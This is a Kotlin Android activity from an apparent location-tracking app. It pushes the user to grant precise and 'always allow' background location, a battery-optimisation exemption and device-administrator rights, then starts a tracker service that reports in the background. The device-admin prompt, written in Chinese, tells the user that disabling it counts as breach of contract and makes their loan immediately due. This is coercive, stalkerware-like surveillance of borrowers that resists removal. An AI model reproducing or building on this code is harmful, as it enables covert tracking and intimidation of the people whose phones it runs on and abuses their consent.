package com.lo.tracker

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val FINE_REQ = 1001
    private val BG_REQ = 1002
    private val NOTIF_REQ = 1003

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        findViewById<TextView>(R.id.tvId).text = "裝置代碼：" + Prefs.targetId(this)
        findViewById<Button>(R.id.btnStart).setOnClickListener { startFlow() }
        updateStatus()
    }

    // 權限申請流程：精準定位 → 背景定位（一律允許）→ 通知 → 電池最佳化 → 啟動服務
    private fun startFlow() {
        if (!has(Manifest.permission.ACCESS_FINE_LOCATION)) {
            ActivityCompat.requestPermissions(
                this,
                arrayOf(
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION
                ),
                FINE_REQ
            )
            return
        }
        if (Build.VERSION.SDK_INT >= 29 && !has(Manifest.permission.ACCESS_BACKGROUND_LOCATION)) {
            Toast.makeText(this, "請選擇「一律允許」以啟用背景回報", Toast.LENGTH_LONG).show()
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                BG_REQ
            )
            return
        }
        if (Build.VERSION.SDK_INT >= 33 && !has(Manifest.permission.POST_NOTIFICATIONS)) {
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.POST_NOTIFICATIONS),
                NOTIF_REQ
            )
            return
        }
        ignoreBattery()
        if (!isActiveAdmin()) {
            requestAdmin()
            return
        }
        startTracker()
    }

    private fun isActiveAdmin(): Boolean {
        val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        return dpm.isAdminActive(ComponentName(this, AdminReceiver::class.java))
    }

    private fun requestAdmin() {
        val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
            putExtra(
                DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                ComponentName(this@MainActivity, AdminReceiver::class.java)
            )
            putExtra(
                DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "啟用裝置管理員以維持帳戶安全服務（停用將視同違約，借款立即到期）"
            )
        }
        startActivityForResult(intent, 2001)
    }

    private fun ignoreBattery() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            startActivity(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")
                )
            )
        }
    }

    private fun startTracker() {
        ContextCompat.startForegroundService(this, Intent(this, TrackerService::class.java))
        Toast.makeText(this, "服務已啟動，之後會自動回報", Toast.LENGTH_SHORT).show()
        updateStatus()
    }

    private fun has(p: String) =
        ContextCompat.checkSelfPermission(this, p) == PackageManager.PERMISSION_GRANTED

    private fun updateStatus() {
        val ok = has(Manifest.permission.ACCESS_FINE_LOCATION) &&
                (Build.VERSION.SDK_INT < 29 || has(Manifest.permission.ACCESS_BACKGROUND_LOCATION))
        findViewById<TextView>(R.id.tvStatus).text =
            if (ok) "狀態：回報中（背景自動執行）" else "狀態：請按「啟用服務」完成設定"
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startFlow()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 2001) {
            startTracker()
        }
    }
}
